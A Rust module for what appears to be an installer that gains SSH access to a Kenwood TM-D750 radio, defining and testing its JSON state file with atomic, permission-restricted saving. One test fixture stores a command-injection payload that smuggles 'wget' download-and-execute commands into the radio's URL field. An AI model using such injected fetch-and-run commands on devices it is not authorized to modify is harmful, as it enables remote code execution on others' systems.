//! The installer state file.
//!
//! The state records what the installer wrote to the radio: the radio
//! identity, the key path, the original URL fields, the payload, the backup
//! and installed files, the original password file, and the host key
//! fingerprint. It is JSON with a version number. Saving is atomic (a unique
//! temporary file in the same directory is renamed into place), the file mode
//! is 600 on Unix, and the state directory is created with mode 700.

use std::fs::{self, DirBuilder, OpenOptions};
use std::io::{ErrorKind, Write as _};
use std::net::Ipv4Addr;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};

use serde::{Deserialize, Serialize};

use crate::error::{Error, Result};
use crate::url::field_problem;

/// The version field read before the full state shape.
#[derive(Deserialize)]
struct VersionOnly {
    version: u32,
}

/// The radio identity recorded in the state.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[non_exhaustive]
pub struct RadioRecord {
    /// The model reported by the radio.
    pub model: String,
    /// The firmware version reported by the radio.
    pub firmware: String,
    /// The radio type reported by the radio, for example `K,2,1`.
    pub radio_type: String,
    /// The radio's IPv4 address, when known.
    pub ip: Option<Ipv4Addr>,
    /// The radio's WLAN MAC address, when known.
    pub mac: Option<String>,
}

/// What the installer wrote to the radio.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[non_exhaustive]
pub struct State {
    /// The state format version, [`State::VERSION`] for this build.
    pub version: u32,
    /// When the state was created, in filename-safe UTC form.
    pub installed_at: String,
    /// The radio identity.
    pub radio: RadioRecord,
    /// The private SSH key path on the laptop.
    pub key_path: PathBuf,
    /// The SSH port configured for the install, when known.
    #[serde(default)]
    pub ssh_port: Option<u16>,
    /// The public SSH key line installed on the radio.
    pub public_key: String,
    /// The original text of the primary URL field.
    pub original_primary_field: String,
    /// The original text of the three URL copies.
    pub original_copies: [String; 3],
    /// The payload that was written to the URL field, when known.
    pub injected_payload: Option<String>,
    /// Backup files saved on the laptop.
    pub backup_files: Vec<String>,
    /// Files installed on the radio.
    pub installed_files: Vec<String>,
    /// The backup directory on the radio's overlay, when one was created.
    pub p19_backup_dir: Option<String>,
    /// The original `/etc/passwd` text, when it was saved.
    pub original_passwd: Option<String>,
    /// Files that did not exist before the install and were added.
    pub added_files: Vec<String>,
    /// The SSH host key fingerprint, when known.
    pub host_key_fingerprint: Option<String>,
}

impl State {
    /// The state format version written by this build.
    pub const VERSION: u32 = 1;

    /// The state file path inside a state directory.
    #[must_use]
    pub fn path(dir: &Path) -> PathBuf {
        dir.join("state.json")
    }

    /// Load the state from a state file path, usually [`State::path`].
    ///
    /// # Errors
    ///
    /// Returns [`Error::State`] when the file is missing, has another
    /// version, or fails validation, [`Error::IoPath`] when it cannot be read,
    /// and [`Error::JsonPath`] when it cannot be parsed as the expected JSON
    /// shape.
    pub fn load(path: &Path) -> Result<Self> {
        let text = match fs::read_to_string(path) {
            Ok(text) => text,
            Err(error) if error.kind() == ErrorKind::NotFound => {
                return Err(Error::State(format!(
                    "state file not found: {}",
                    path.display()
                )));
            }
            Err(error) => {
                return Err(Error::IoPath {
                    action: "could not read state file".to_owned(),
                    path: path.to_path_buf(),
                    source: error,
                });
            }
        };
        let version: VersionOnly =
            serde_json::from_str(&text).map_err(|source| Error::JsonPath {
                action: "could not parse state file".to_owned(),
                path: path.to_path_buf(),
                source,
            })?;
        if version.version != Self::VERSION {
            return Err(Error::State(format!(
                "unsupported state version {} in {} (expected {})",
                version.version,
                path.display(),
                Self::VERSION
            )));
        }
        let state: Self = serde_json::from_str(&text).map_err(|source| Error::JsonPath {
            action: "could not parse state file".to_owned(),
            path: path.to_path_buf(),
            source,
        })?;
        state.validate()?;
        Ok(state)
    }

    /// Save the state to a state file path, usually [`State::path`].
    ///
    /// Parent directories are created with mode 700 on Unix. The file is
    /// written to a unique temporary file in the same directory with mode 600
    /// on Unix and renamed into place.
    ///
    /// # Errors
    ///
    /// Returns [`Error::State`] when the state is invalid, [`Error::IoPath`]
    /// when the directory cannot be created, the file cannot be written, or
    /// the rename fails, and [`Error::JsonPath`] when the state cannot be
    /// serialized.
    pub fn save(&self, path: &Path) -> Result<()> {
        self.validate()?;
        if let Some(parent) = path
            .parent()
            .filter(|parent| !parent.as_os_str().is_empty())
        {
            ensure_dir(parent)?;
        }
        let mut json = serde_json::to_string_pretty(self).map_err(|source| Error::JsonPath {
            action: "could not serialize state".to_owned(),
            path: path.to_path_buf(),
            source,
        })?;
        json.push('\n');
        let (temp, mut file) = create_temp(path)?;
        let write_result = (|| -> std::io::Result<()> {
            file.write_all(json.as_bytes())?;
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt as _;
                file.set_permissions(fs::Permissions::from_mode(0o600))?;
            }
            file.sync_all()?;
            Ok(())
        })();
        if let Err(error) = write_result {
            drop(file);
            drop(fs::remove_file(&temp));
            return Err(Error::IoPath {
                action: "could not write state file".to_owned(),
                path: temp,
                source: error,
            });
        }
        drop(file);
        fs::rename(&temp, path).map_err(|error| {
            drop(fs::remove_file(&temp));
            Error::IoPath {
                action: "could not replace state file".to_owned(),
                path: path.to_path_buf(),
                source: error,
            }
        })?;
        #[cfg(unix)]
        sync_parent(path);
        Ok(())
    }

    /// Check the state version and field invariants.
    ///
    /// # Errors
    ///
    /// Returns [`Error::State`] when the version is not [`State::VERSION`],
    /// `ssh_port` is zero, a URL field is too long or not printable ASCII, the
    /// key path is not valid UTF-8, or the public key is empty.
    pub fn validate(&self) -> Result<()> {
        if self.version != Self::VERSION {
            return Err(Error::State(format!(
                "unsupported state version {} (expected {})",
                self.version,
                Self::VERSION
            )));
        }
        if self.ssh_port == Some(0) {
            return Err(Error::State(
                "ssh_port must be between 1 and 65535".to_owned(),
            ));
        }
        validate_field("original_primary_field", &self.original_primary_field)?;
        for (index, copy) in self.original_copies.iter().enumerate() {
            validate_field(&format!("original_copies[{index}]"), copy)?;
        }
        if let Some(payload) = &self.injected_payload {
            validate_field("injected_payload", payload)?;
        }
        if self.key_path.to_str().is_none() {
            return Err(Error::State(format!(
                "key_path is not valid UTF-8: {}",
                self.key_path.display()
            )));
        }
        if self.public_key.trim().is_empty() {
            return Err(Error::State("public_key is empty".to_owned()));
        }
        Ok(())
    }

    /// Create a new state for an install.
    ///
    /// `injected_payload` is the payload written to the URL field. The
    /// original URL fields and the payload must fit the 96-byte printable
    /// ASCII field.
    ///
    /// # Errors
    ///
    /// Returns [`Error::State`] when an original URL field or the payload is
    /// longer than 96 bytes or contains a byte that is not printable ASCII,
    /// the key path is not valid UTF-8, or the public key is empty.
    pub fn new(
        radio: RadioRecord,
        key_path: PathBuf,
        public_key: String,
        original_primary_field: String,
        original_copies: [String; 3],
        injected_payload: String,
    ) -> Result<Self> {
        let state = Self {
            version: Self::VERSION,
            installed_at: timestamp(),
            radio,
            key_path,
            ssh_port: None,
            public_key,
            original_primary_field,
            original_copies,
            injected_payload: Some(injected_payload),
            backup_files: Vec::new(),
            installed_files: Vec::new(),
            p19_backup_dir: None,
            original_passwd: None,
            added_files: Vec::new(),
            host_key_fingerprint: None,
        };
        state.validate()?;
        Ok(state)
    }

    /// Reset the per-install fields before a reinstall.
    ///
    /// The radio identity, key path, public key, original URL fields, SSH
    /// port, and backup history are kept. The install timestamp and the
    /// per-install file lists, backup directory, original password file, and
    /// host key fingerprint are cleared.
    pub fn reset_for_install(&mut self) {
        self.installed_at = timestamp();
        self.installed_files.clear();
        self.added_files.clear();
        self.p19_backup_dir = None;
        self.original_passwd = None;
        self.host_key_fingerprint = None;
    }

    /// Clear the per-install fields after an uninstall.
    ///
    /// The radio identity, key path, public key, original URL fields, and
    /// backup history are kept.
    pub fn clear_install_fields(&mut self) {
        self.installed_files.clear();
        self.added_files.clear();
        self.p19_backup_dir = None;
        self.original_passwd = None;
        self.host_key_fingerprint = None;
    }
}

/// Create a state directory with mode 700 on Unix when it is missing.
///
/// Existing directories keep their mode.
///
/// # Errors
///
/// Returns [`Error::IoPath`] when the directory cannot be created.
pub fn ensure_dir(path: &Path) -> Result<()> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::DirBuilderExt as _;
        let mut builder = DirBuilder::new();
        let _ = builder.recursive(true).mode(0o700);
        builder.create(path).map_err(|error| Error::IoPath {
            action: "could not create directory".to_owned(),
            path: path.to_path_buf(),
            source: error,
        })?;
    }
    #[cfg(not(unix))]
    {
        fs::create_dir_all(path).map_err(|error| Error::IoPath {
            action: "could not create directory".to_owned(),
            path: path.to_path_buf(),
            source: error,
        })?;
    }
    Ok(())
}

/// The current UTC time as a filename-safe stamp, for example
/// `20261225T170304Z`.
#[must_use]
pub fn timestamp() -> String {
    let now = time::OffsetDateTime::now_utc();
    format!(
        "{:04}{:02}{:02}T{:02}{:02}{:02}Z",
        now.year(),
        u8::from(now.month()),
        now.day(),
        now.hour(),
        now.minute(),
        now.second()
    )
}

/// A unique filename-safe stamp for backups, for example
/// `20261225T170304Z-12345-0`.
#[must_use]
pub fn backup_stamp() -> String {
    static COUNTER: AtomicU64 = AtomicU64::new(0);
    let counter = COUNTER.fetch_add(1, Ordering::Relaxed);
    format!("{}-{}-{counter}", timestamp(), std::process::id())
}

/// Check that a URL field text fits the 96-byte printable ASCII field.
fn validate_field(name: &str, value: &str) -> Result<()> {
    if let Some(problem) = field_problem(value) {
        return Err(Error::State(format!("{name} {problem}")));
    }
    Ok(())
}

/// Create a unique temporary file next to a state file path.
fn create_temp(path: &Path) -> Result<(PathBuf, fs::File)> {
    for _ in 0..10 {
        let temp = temp_path(path);
        let mut options = OpenOptions::new();
        let _ = options.write(true).create_new(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt as _;
            let _ = options.mode(0o600);
        }
        match options.open(&temp) {
            Ok(file) => return Ok((temp, file)),
            Err(error) if error.kind() == ErrorKind::AlreadyExists => {}
            Err(error) => {
                return Err(Error::IoPath {
                    action: "could not create temporary state file".to_owned(),
                    path: temp,
                    source: error,
                });
            }
        }
    }
    Err(Error::State(format!(
        "could not create a unique temporary state file next to {}",
        path.display()
    )))
}

/// The temporary file path next to a state file path.
#[must_use]
fn temp_path(path: &Path) -> PathBuf {
    static COUNTER: AtomicU64 = AtomicU64::new(0);
    let counter = COUNTER.fetch_add(1, Ordering::Relaxed);
    let name = format!(".tmd750-state-{}-{counter}.tmp", std::process::id());
    path.with_file_name(name)
}

/// Sync the parent directory of a state file on Unix.
#[cfg(unix)]
fn sync_parent(path: &Path) {
    if let Some(parent) = path
        .parent()
        .filter(|parent| !parent.as_os_str().is_empty())
        && let Ok(directory) = fs::File::open(parent)
    {
        drop(directory.sync_all());
    }
}

#[cfg(test)]
mod tests {
    #[cfg(unix)]
    use std::os::unix::fs::PermissionsExt as _;

    use super::*;
    use crate::url::URL_FIELD_LEN;
    use tempfile::tempdir;

    fn radio() -> RadioRecord {
        RadioRecord {
            model: "TM-D750".to_owned(),
            firmware: "1.02".to_owned(),
            radio_type: "K,2,1".to_owned(),
            ip: Some(Ipv4Addr::new(192, 168, 1, 42)),
            mac: Some("aa:bb:cc:dd:ee:ff".to_owned()),
        }
    }

    fn sample_state() -> State {
        State::new(
            radio(),
            PathBuf::from("/tmp/tmd750-linux_ed25519"),
            "ssh-ed25519 AAAA test tmd750-linux".to_owned(),
            "http://xlx.example/xlx_hostfile.txt".to_owned(),
            [
                "http://xlx.example/xlx_hostfile.txt".to_owned(),
                "http://xlx.example/xlx_hostfile.txt".to_owned(),
                "http://xlx.example/xlx_hostfile.txt".to_owned(),
            ],
            "http://192.168.1.10:8000/x;wget -qO /tmp/p http://192.168.1.10:8000/p;. /tmp/p"
                .to_owned(),
        )
        .unwrap()
    }

    fn temp_files(dir: &Path) -> Vec<String> {
        fs::read_dir(dir)
            .unwrap()
            .filter_map(Result::ok)
            .map(|entry| entry.file_name().to_string_lossy().into_owned())
            .filter(|name| name.contains(".tmp"))
            .collect()
    }

    #[test]
    fn timestamp_is_filename_safe_utc() {
        let stamp = timestamp();
        assert_eq!(stamp.len(), 16, "stamp length: {stamp}");
        let bytes = stamp.as_bytes();
        assert_eq!(bytes[8], b'T', "date and time separator: {stamp}");
        assert_eq!(bytes[15], b'Z', "UTC suffix: {stamp}");
        for (index, byte) in bytes.iter().enumerate() {
            if index == 8 || index == 15 {
                continue;
            }
            assert!(byte.is_ascii_digit(), "digit at {index} in {stamp}");
        }
    }

    #[test]
    fn backup_stamp_is_unique_and_filename_safe() {
        let first = backup_stamp();
        let second = backup_stamp();
        assert_ne!(first, second, "backup stamps should be unique");
        assert!(
            first
                .bytes()
                .all(|byte| byte.is_ascii_alphanumeric() || byte == b'-'),
            "backup stamp should be filename-safe: {first}"
        );
    }

    #[test]
    fn new_sets_defaults() {
        let state = sample_state();
        assert_eq!(state.version, State::VERSION, "version");
        assert_eq!(State::VERSION, 1, "version is 1");
        assert!(!state.installed_at.is_empty(), "installed_at is set");
        assert_eq!(state.radio, radio(), "radio record");
        assert_eq!(
            state.key_path,
            PathBuf::from("/tmp/tmd750-linux_ed25519"),
            "key path"
        );
        assert_eq!(state.ssh_port, None, "no SSH port recorded yet");
        assert_eq!(
            state.original_primary_field, "http://xlx.example/xlx_hostfile.txt",
            "original primary field"
        );
        assert_eq!(
            state.original_copies,
            [
                "http://xlx.example/xlx_hostfile.txt".to_owned(),
                "http://xlx.example/xlx_hostfile.txt".to_owned(),
                "http://xlx.example/xlx_hostfile.txt".to_owned(),
            ],
            "original copies"
        );
        assert!(
            state.injected_payload.is_some(),
            "injected payload is recorded"
        );
        assert!(state.backup_files.is_empty(), "no backups yet");
        assert!(state.installed_files.is_empty(), "no installed files yet");
        assert_eq!(state.p19_backup_dir, None, "no p19 backup yet");
        assert_eq!(state.original_passwd, None, "no original passwd yet");
        assert!(state.added_files.is_empty(), "no added files yet");
        assert_eq!(state.host_key_fingerprint, None, "no fingerprint yet");
    }

    #[test]
    fn new_rejects_fields_that_do_not_fit() {
        let too_long = "x".repeat(URL_FIELD_LEN + 1);
        let error = State::new(
            radio(),
            PathBuf::from("/tmp/key"),
            "ssh-ed25519 AAAA".to_owned(),
            too_long,
            [String::new(), String::new(), String::new()],
            "payload".to_owned(),
        )
        .unwrap_err();
        assert!(
            matches!(&error, Error::State(_)),
            "long primary field is rejected: {error}"
        );
        let error = State::new(
            radio(),
            PathBuf::from("/tmp/key"),
            "ssh-ed25519 AAAA".to_owned(),
            String::new(),
            [String::new(), "bad\u{7f}".to_owned(), String::new()],
            "payload".to_owned(),
        )
        .unwrap_err();
        assert!(
            matches!(&error, Error::State(_)),
            "non-printable copy is rejected: {error}"
        );
        let error = State::new(
            radio(),
            PathBuf::from("/tmp/key"),
            "ssh-ed25519 AAAA".to_owned(),
            String::new(),
            [String::new(), String::new(), String::new()],
            "bad\u{e9}".to_owned(),
        )
        .unwrap_err();
        assert!(
            matches!(&error, Error::State(_)),
            "non-printable payload is rejected: {error}"
        );
    }

    #[test]
    fn new_accepts_exactly_96_bytes() {
        let field = "x".repeat(URL_FIELD_LEN);
        let state = State::new(
            radio(),
            PathBuf::from("/tmp/key"),
            "ssh-ed25519 AAAA".to_owned(),
            field.clone(),
            [field.clone(), field.clone(), field.clone()],
            field,
        )
        .unwrap();
        assert_eq!(
            state.original_primary_field.len(),
            URL_FIELD_LEN,
            "exactly 96 bytes fits"
        );
    }

    #[test]
    fn path_is_state_json_in_the_directory() {
        let dir = Path::new("/tmp/tmd750-state");
        assert_eq!(
            State::path(dir),
            PathBuf::from("/tmp/tmd750-state/state.json"),
            "state file path"
        );
    }

    #[test]
    fn save_and_load_round_trip() {
        let dir = tempdir().unwrap();
        let state_dir = dir.path().join("nested").join("state");
        let path = State::path(&state_dir);
        let mut state = sample_state();
        state.backup_files.push("backup.d750".to_owned());
        state
            .installed_files
            .push("/etc/dropbear/dropbear".to_owned());
        state.p19_backup_dir = Some("/etc/dropbear.backup-20261225T170304Z".to_owned());
        state.original_passwd = Some("root:x:0:0:root:/home/root:/bin/sh\n".to_owned());
        state
            .added_files
            .push("/etc/ld.so.conf.d/armhf.conf".to_owned());
        state.host_key_fingerprint = Some("SHA256:abc".to_owned());
        state.ssh_port = Some(2222);
        state.save(&path).unwrap();
        assert!(path.exists(), "state file exists");
        assert!(
            temp_files(&state_dir).is_empty(),
            "temporary file was renamed"
        );
        #[cfg(unix)]
        {
            let mode = fs::metadata(&path).unwrap().permissions().mode() & 0o777;
            assert_eq!(mode, 0o600, "state file mode is 600");
            let dir_mode = fs::metadata(&state_dir).unwrap().permissions().mode() & 0o777;
            assert_eq!(dir_mode, 0o700, "state directory mode is 700");
        }
        let loaded = State::load(&path).unwrap();
        assert_eq!(loaded, state, "state round trip");
    }

    #[test]
    fn save_overwrites_an_existing_file() {
        let dir = tempdir().unwrap();
        let path = State::path(dir.path());
        let mut state = sample_state();
        state.save(&path).unwrap();
        state.host_key_fingerprint = Some("SHA256:changed".to_owned());
        state.save(&path).unwrap();
        let loaded = State::load(&path).unwrap();
        assert_eq!(loaded, state, "second save replaced the file");
    }

    #[test]
    fn save_rejects_invalid_state() {
        let dir = tempdir().unwrap();
        let path = State::path(dir.path());
        let mut state = sample_state();
        state.ssh_port = Some(0);
        let error = state.save(&path).unwrap_err();
        assert!(
            matches!(&error, Error::State(_)),
            "zero ssh_port is rejected on save: {error}"
        );
        assert!(!path.exists(), "invalid state is not written");
    }

    #[test]
    fn load_reports_missing_wrong_version_and_invalid_json() {
        let dir = tempdir().unwrap();
        let path = State::path(dir.path());
        let error = State::load(&path).unwrap_err();
        assert!(
            matches!(&error, Error::State(_)),
            "missing state file is a state error: {error}"
        );
        let mut state = sample_state();
        state.version = 2;
        fs::write(&path, serde_json::to_string_pretty(&state).unwrap()).unwrap();
        let error = State::load(&path).unwrap_err();
        assert!(
            matches!(&error, Error::State(_)),
            "wrong version is a state error: {error}"
        );
        assert!(
            error.to_string().contains("unsupported state version 2"),
            "wrong version is named: {error}"
        );
        fs::write(&path, "not json").unwrap();
        let error = State::load(&path).unwrap_err();
        assert!(
            matches!(&error, Error::JsonPath { .. }),
            "invalid JSON is a JSON error: {error}"
        );
    }

    #[test]
    fn version_two_with_a_changed_shape_reports_the_version() {
        let dir = tempdir().unwrap();
        let path = State::path(dir.path());
        fs::write(&path, r#"{"version": 2, "renamed": true}"#).unwrap();
        let error = State::load(&path).unwrap_err();
        assert!(
            matches!(&error, Error::State(_)),
            "version 2 is a state error: {error}"
        );
        assert!(
            error.to_string().contains("unsupported state version 2"),
            "version 2 is named before the full shape: {error}"
        );
    }

    #[test]
    fn load_rejects_zero_ssh_port_and_invalid_fields() {
        let dir = tempdir().unwrap();
        let path = State::path(dir.path());
        let mut state = sample_state();
        state.ssh_port = Some(0);
        fs::write(&path, serde_json::to_string_pretty(&state).unwrap()).unwrap();
        let error = State::load(&path).unwrap_err();
        assert!(
            matches!(&error, Error::State(_)),
            "zero ssh_port is rejected on load: {error}"
        );

        let mut state = sample_state();
        state.original_copies[1] = "bad\u{7f}".to_owned();
        fs::write(&path, serde_json::to_string_pretty(&state).unwrap()).unwrap();
        let error = State::load(&path).unwrap_err();
        assert!(
            matches!(&error, Error::State(_)),
            "invalid copy is rejected on load: {error}"
        );
        assert!(
            error.to_string().contains("original_copies[1]"),
            "the failing copy index is named: {error}"
        );
    }

    #[test]
    fn load_reads_the_documented_field_names() {
        let dir = tempdir().unwrap();
        let path = State::path(dir.path());
        let json = r#"{
            "version": 1,
            "installed_at": "20261225T170304Z",
            "radio": {
                "model": "TM-D750",
                "firmware": "1.03",
                "radio_type": "K,2,1",
                "ip": "192.168.1.42",
                "mac": null
            },
            "key_path": "/tmp/key",
            "public_key": "ssh-ed25519 AAAA",
            "original_primary_field": "http://xlx.example/xlx_hostfile.txt",
            "original_copies": ["a", "b", "c"],
            "injected_payload": null,
            "backup_files": [],
            "installed_files": [],
            "p19_backup_dir": null,
            "original_passwd": null,
            "added_files": [],
            "host_key_fingerprint": null,
            "unknown_field": true
        }"#;
        fs::write(&path, json).unwrap();
        let state = State::load(&path).unwrap();
        assert_eq!(state.version, 1, "version");
        assert_eq!(state.installed_at, "20261225T170304Z", "installed_at");
        assert_eq!(state.radio.firmware, "1.03", "firmware");
        assert_eq!(
            state.radio.ip,
            Some(Ipv4Addr::new(192, 168, 1, 42)),
            "radio ip"
        );
        assert_eq!(state.radio.mac, None, "radio mac");
        assert_eq!(state.original_copies, ["a", "b", "c"], "copies");
        assert_eq!(state.injected_payload, None, "injected payload");
        assert_eq!(state.ssh_port, None, "old state without ssh_port loads");
    }

    #[test]
    fn reset_for_install_clears_per_install_fields() {
        let mut state = sample_state();
        state
            .installed_files
            .push("/etc/dropbear/dropbear".to_owned());
        state.added_files.push("/etc/shadow".to_owned());
        state.p19_backup_dir = Some("/etc/dropbear.backup-old".to_owned());
        state.original_passwd = Some("root:x:0:0:root:/home/root:/bin/sh\n".to_owned());
        state.host_key_fingerprint = Some("SHA256:old".to_owned());
        state.backup_files.push("backup.d750".to_owned());

        state.reset_for_install();

        assert!(state.installed_files.is_empty(), "installed files cleared");
        assert!(state.added_files.is_empty(), "added files cleared");
        assert_eq!(state.p19_backup_dir, None, "backup dir cleared");
        assert_eq!(state.original_passwd, None, "original passwd cleared");
        assert_eq!(state.host_key_fingerprint, None, "fingerprint cleared");
        assert_eq!(
            state.backup_files,
            vec!["backup.d750".to_owned()],
            "backup history kept"
        );
    }

    #[test]
    fn temp_paths_are_unique() {
        let path = Path::new("/tmp/state.json");
        let first = temp_path(path);
        let second = temp_path(path);
        assert_ne!(first, second, "temporary paths should be unique");
        assert_eq!(
            first.parent(),
            path.parent(),
            "temporary file stays in the same directory"
        );
    }
}
